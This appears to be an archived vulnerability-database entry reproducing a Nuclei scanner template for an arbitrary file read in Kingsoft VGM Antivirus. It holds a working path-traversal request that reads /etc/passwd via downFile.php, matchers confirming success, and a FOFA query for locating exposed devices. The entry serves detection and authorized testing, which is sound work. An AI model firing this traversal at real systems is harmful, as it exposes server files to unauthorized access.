---
title: 'kingsoft-vgm-lfi: Kingsoft VGM Antivirus - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: kingsoft
product: Kingsoft VGM Antivirus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kingsoft-vgm-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Df_QgSINmMgCdBdnehCofqS43ZzlsJHKPIWee3SS_vcGBQjLXr95XEYP8kWZwTcoXi2T5gAnOEE7y_xy6757hSFJKQVqMhZBH0miYGzf6iv8
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/8391
---

# kingsoft-vgm-lfi: Kingsoft VGM Antivirus - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Df_QgSINmMgCdBdnehCofqS43ZzlsJHKPIWee3SS_vcGBQjLXr95XEYP8kWZwTcoXi2T5gAnOEE7y_xy6757hSFJKQVqMhZBH0miYGzf6iv8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Kingsoft VGM Antivirus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in Kingsoft Antivirus. An attacker can obtain any file on the server through the vulnerability.

## PoC

```yaml
id: kingsoft-vgm-lfi

info:
  name: Kingsoft VGM Antivirus - Arbitrary File Read
  author: abbas.heybati
  severity: high
  description: |
    There is an arbitrary file reading vulnerability in Kingsoft Antivirus. An attacker can obtain any file on the server through the vulnerability.
  reference:
    - https://mp.weixin.qq.com/s?__biz=MzkyMjE3MjEyNQ==&mid=2247486073&idx=1&sn=8e61e162262585bb8ce973b61df989b4&chksm=c1f925cbf68eacddfe441b8f1861e88068039712e467fb9bbe91eae31d439286c7147d197b07
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/kongsoft-vgm-antivirus-wall-rce.yaml
  classification:
    cpe: cpe:2.3:a:kingsoft:kingsoft_antivirus:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: kingsoft
    product: kingsoft_antivirus
    fofa-query: title="金山VGM防毒墙"
  tags: kingsoft,vgm,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/downFile.php?filename=../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: header
        words:
          - "application/force-download"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206e8979cf2a9c6baf234ea606ded7b1a469bec528e05f1867eacaf8cd6a767ef7022100a5270db7964efefafff7ab2400a4fd0886303d007d5375446f63a55e3619b0f2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kingsoft-vgm-lfi-kingsoft-vgm-antivirus-arbitrary-file-read.yaml`](../../pocs/2025/2025_kingsoft-vgm-lfi-kingsoft-vgm-antivirus-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/kingsoft-vgm-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/8391
